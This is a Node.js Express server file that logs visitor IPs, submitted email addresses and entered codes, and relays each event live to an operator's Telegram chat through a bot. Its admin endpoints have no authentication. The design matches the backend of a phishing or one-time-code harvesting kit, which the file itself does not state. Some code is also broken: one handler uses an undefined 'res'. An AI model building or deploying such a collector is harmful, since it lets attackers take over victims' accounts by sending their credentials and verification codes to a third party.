const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = 5000;

app.use(cors());
app.use(bodyParser.json());

// Simple config file to store Bot Token and Chat ID
const CONFIG_FILE = path.join(__dirname, 'config.json');
const LOGS_FILE = path.join(__dirname, 'user_logs.json');

let config = { botToken: '', chatId: '' };
let logs = [];

// Load config and logs on start
if (fs.existsSync(CONFIG_FILE)) config = JSON.parse(fs.readFileSync(CONFIG_FILE));
if (fs.existsSync(LOGS_FILE)) logs = JSON.parse(fs.readFileSync(LOGS_FILE));

const bot = new TelegramBot(config.botToken, { polling: true });

// Helper to save data
const saveConfig = () => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));
const saveLogs = () => fs.writeFileSync(LOGS_FILE, JSON.stringify(logs));

// Helper to identify user by IP (simple hash for this demo)
const generateUserId = (ip) => `USER-${ip.split('.').join('-')}`;

// Helper to send Telegram Message
const sendTG = (message) => {
    if (config.botToken && config.chatId) {
        bot.sendMessage(config.chatId, message).catch(console.error);
    }
};

// Endpoint: Set Admin Config
app.post('/api/admin/config', (req, body) => {
    const { botToken, chatId } = req.body;
    config.botToken = botToken;
    config.chatId = chatId;
    saveConfig();
    sendTG(`✅ Settings Updated. Ready to receive logs.`);
    res.send({ success: true });
});

// Endpoint: Get Logs
app.get('/api/admin/logs', (req, res) => {
    res.send(logs);
});

// Endpoint: Track User Actions
app.post('/api/track', (req, res) => {
    const { type, data } = req.body;
    
    // Get Client IP
    const clientIp = req.ip || req.headers['x-forwarded-for'] || 'Unknown';
    const userId = generateUserId(clientIp);

    const logEntry = {
        userId,
        ip: clientIp,
        timestamp: new Date().toISOString(),
        type,
        details: data
    };

    logs.push(logEntry);
    saveLogs();

    // SEND NOTIFICATION TO ADMIN
    let message = `🚨 **NEW EVENT: ${type.toUpperCase()}**\n`;
    message += `User ID: *${userId}*\n`;
    message += `IP: ${clientIp}\n`;
    
    if (data.email) message += `Email: ${data.email}\n`;
    if (data.code) message += `Code Entered: *${data.code}*\n`;
    if (data.status) message += `Status: ${data.status}\n`;

    try {
        bot.sendMessage(config.chatId, message, { parse_mode: 'Markdown' });
        res.send({ success: true, userId });
    } catch (error) {
        console.error('Telegram Error:', error);
        res.send({ success: false, error: 'Telegram API Error' });
    }
});

app.listen(PORT, () => {
    console.log(`Server running on http://localhost:${PORT}`);
});
